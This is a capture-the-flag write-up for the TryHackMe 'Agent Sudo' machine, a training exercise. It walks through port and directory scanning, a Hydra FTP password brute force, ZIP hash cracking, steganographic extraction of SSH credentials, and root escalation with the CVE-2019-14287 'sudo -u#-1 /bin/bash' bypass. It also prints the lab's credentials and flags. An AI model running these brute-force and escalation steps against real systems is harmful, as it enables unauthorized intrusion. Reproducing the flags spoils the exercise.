![](images/12.png)
## **1. Introduction**

**Agent Sudo** is a Linux-based TryHackMe machine. The objective is to enumerate the target, discover credentials through FTP and steganography, gain SSH access, and exploit a sudo misconfiguration to obtain root privileges.

**Target IP:** `10.49.188.134`

**Tools used:**

- Nmap
    
- Gobuster
    
- Hydra
    
- FTP
    
- Binwalk
    
- John the Ripper
    
- 7-Zip
    
- Base64
    
- Steghide
    
- SSH
    

## **2. Reconnaissance – Nmap Scan**

First, I performed an Nmap scan to identify open ports and running services.

**Command:**

```
nmap -A -sC -sV -T4 10.49.188.134
```

**Results:**

![](images/13.png)

| Port | Service | Version       |
| ---- | ------- | ------------- |
| 21   | FTP     | vsftpd 3.0.3  |
| 22   | SSH     | OpenSSH 7.6p1 |
| 80   | HTTP    | Apache 2.4.29 |

**Observations:**

- FTP is running on port 21.
    
- SSH is running on port 22.
    
- Apache web server is running on port 80.
    
- The target is running Ubuntu Linux.
    

How many open ports? `3`
## **3. Web Enumeration – Gobuster**

Next, I performed directory enumeration against the web server using Gobuster.

**Command:**

```
gobuster dir -u http://10.49.188.134 \
-w /usr/share/wordlists/dirb/common.txt
```

**Results:**

```
.htaccess       (Status: 403)
.hta            (Status: 403)
.htpasswd       (Status: 403)
index.php       (Status: 200)
server-status   (Status: 403)
```

No interesting directories were discovered.

I then used curl to inspect the website.

```
http://10.49.188.134
```

**Website response:**

How do you redirect yourself to a secret page? `user-agent`

![](images/11.png)
What is the agent name? `chris`

    

This suggested that FTP might be a good starting point.

## **4. FTP Brute Force – Hydra**

Since FTP was open and the website mentioned Chris's weak password, I attempted a password brute-force attack using Hydra.

**Command:**

```
hydra -l chris -P /usr/share/wordlists/rockyou.txt ftp://10.49.188.134
```

![](images/15.png)
Password discovered

```
[21][ftp] host: 10.49.188.134
login: chris
password: crystal
```

I successfully discovered Chris's FTP credentials.

FTP password `crystal`
### **FTP Login**

```
ftp 10.49.188.134
```

![](images/16.png)
Credentials:

```
Username: chris
Password: crystal
```

After logging in, I listed the available files.

```
ls
```

**Files found:**

```
To_agentJ.txt
cute-alien.jpg
cutie.png
```

I downloaded all files using:

```
mget *
```

These files would be useful for further investigation.

## **5. PNG File Analysis – Binwalk**

I started by analyzing `cutie.png` using Binwalk.

**Command:**

```
binwalk -e cutie.png
```

![](images/17.png)
**Output:**

```
DECIMAL       HEXADECIMAL     DESCRIPTION

869           0x365           Zlib compressed data
34562         0x8702          Zip archive data, encrypted
```

Binwalk identified an embedded encrypted ZIP archive inside the PNG image.

The extracted directory contained:

```
365
365.zlib
8702.zip
```

### **Extracting the ZIP password hash**

I used `zip2john` to extract the password hash.

![](images/18.png)
```
zip2john 8702.zip > zip_hash.txt
```

Then I used John the Ripper with the RockYou wordlist.

```
john zip_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

Password cracked

```
alien (8702.zip/To_agentR.txt)
```

The ZIP password was:

```
alien
```

Zip file password `alien`
### **Extracting the ZIP archive**

I installed 7-Zip:

```
sudo apt install p7zip-full
```

![](images/19.png)

On my Kali installation, the package manager selected `7zip`.

Then I extracted the archive:

```
7z x -palien 8702.zip
```

The extracted file was:

```
To_agentR.txt
```

I read its contents:

```
cat To_agentR.txt
```

**Message:**

```
Agent C,

We need to send the picture to 'QXJlYTUx'
as soon as possible!

By,
Agent R
```

### **Base64 Decoding**

The string `QXJlYTUx` looked like Base64 encoded text.

I decoded it using:

```
echo "QXJlYTUx" | base64 -d
```

**Output:**

```
Area51
```

This gave me another possible clue for the next stage.

steg password `Area51`
## **6. Image Steganography – Steghide**

![](images/110.png)
Next, I investigated the other downloaded image, `cute-alien.jpg`.

I used Steghide to check for hidden data.

```
steghide extract -sf cute-alien.jpg
```

After entering the passphrase, Steghide successfully extracted a file.

```
wrote extracted data to "message.txt".
```

I read the extracted message:

```
cat message.txt
```

**Message:**

```
Hi james,

Glad you find this message.
Your login password is hackerrules!

Don't ask me why the password look cheesy,
ask agent R who set this password for you.

Your buddy,
chris
```

Who is the other agent (in full name)? `james`

SSH password `hackerrules!`
### **Credentials discovered**

**SSH Credentials**

Found

|Field|Value|
|---|---|
|Username|`james`|
|Password|`hackerrules!`|

## **7. SSH Login – Initial Access**

![](images/111.png)

Using the credentials discovered in the hidden message, I connected to the target through SSH.

**Command:**

```
ssh james@10.49.188.134
```

Password:

```
hackerrules!
```

Successfully logged in to the machine.

The system identified itself as:

```
Ubuntu 18.04.3 LTS
```

I listed the files in James's home directory.

```
ls
```

Output:

```
Alien_autospy.jpg
user_flag.txt
```

### **User Flag**

I read the user flag:

```
cat user_flag.txt
```

User flag captured

```
b03d975e8c92a7c04146cfa7a5a313c7
```

What is the user flag?  b03d975e8c92a7c04146cfa7a5a313c7


What is the incident of the photo called? `Roswell alien autopsy`
We had to download the image we saw within James’s user into the root user in order to reverse search it using Google, and using some OSINT search skills, we were able to find the incident as reported by Fox News


CVE number for the escalation
[CVE-2019-14287](https://www.exploit-db.com/exploits/47502)
## **8. Privilege Escalation – Sudo Misconfiguration**

After obtaining the user flag, I checked which commands James could execute using sudo.

![](images/112.png)
**Command:**

```
sudo -l
```

Output:

```
Matching Defaults entries for james:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User james may run the following commands:
    (ALL, !root) /bin/bash
```

### **Understanding the vulnerability**

The important line is:

```
(ALL, !root) /bin/bash
```

It means James can execute `/bin/bash` as any user except root.

However, this configuration is vulnerable to a known sudo security issue involving negative user IDs.

The sudo command supports specifying a user by UID using `-u#UID`.

In Linux:

```
UID 0 = root
UID -1 = interpreted as an invalid UID
```

In vulnerable sudo versions, the UID `-1` can be converted to UID `0`, allowing the restriction to be bypassed.

### **Exploiting the vulnerability**

I executed:

```
sudo -u#-1 /bin/bash
```

Root shell obtained

I verified my privileges:

```
whoami
```

Output:

```
root
```

Successfully escalated privileges to root!

## **9. Root Flag**

After obtaining the root shell, I navigated to the root directory.

```
cd /root
ls
```

Then I read the root flag:

```
cat /root/root.txt
```

**Root flag:**

```
b53a02f55b57d4439e3341834d70c062
```

Machine completed – Root obtained

What is the root flag? b53a02f55b57d4439e3341834d70c062


Who is Agent R? `DesKel`
## **10. Attack Path Summary**

1. **Nmap Enumeration**
    
    Discovered FTP (21), SSH (22), and HTTP (80).
    
2. **Web Enumeration**
    
    Found a message mentioning Chris and a weak password.
    
3. **FTP Brute Force**
    
    Discovered `chris:crystal` using Hydra.
    
4. **File Enumeration**
    
    Downloaded `To_agentJ.txt`, `cute-alien.jpg`, and `cutie.png`.
    
5. **Binwalk + John the Ripper**
    
    Extracted an encrypted ZIP and cracked its password: `alien`.
    
6. **Base64 Decoding**
    
    Decoded `QXJlYTUx` into `Area51`.
    
7. **Steganography**
    
    Used Steghide to extract James's password: `hackerrules!`.
    
8. **SSH Access**
    
    Logged in as James and captured the user flag.
    
9. **Privilege Escalation**
    
    Exploited the sudo negative UID vulnerability using `sudo -u#-1 /bin/bash`.
    
10. **Root Access**
    
    Captured the root flag.
    

## **11. Important Concepts Learned**

|Tool / Technique|Purpose|
|---|---|
|Nmap|Port and service enumeration|
|Gobuster|Web directory enumeration|
|Hydra|FTP password brute forcing|
|FTP|File transfer|
|Binwalk|Finding embedded files|
|zip2john|Extracting ZIP password hashes|
|John|Password cracking|
|7-Zip|Extracting encrypted ZIP archives|
|Base64|Decoding encoded strings|
|Steghide|Extracting hidden data from images|
|SSH|Remote Linux access|
|sudo|Privilege escalation|

**Final lesson:** This machine demonstrates how weak passwords, hidden information in image files, and improperly configured sudo permissions can lead to complete system compromise.

_Note:_ The sudo negative UID technique is associated with CVE-2019-14287. It affects specific vulnerable sudo versions and configurations; it is not a universal sudo bypass.
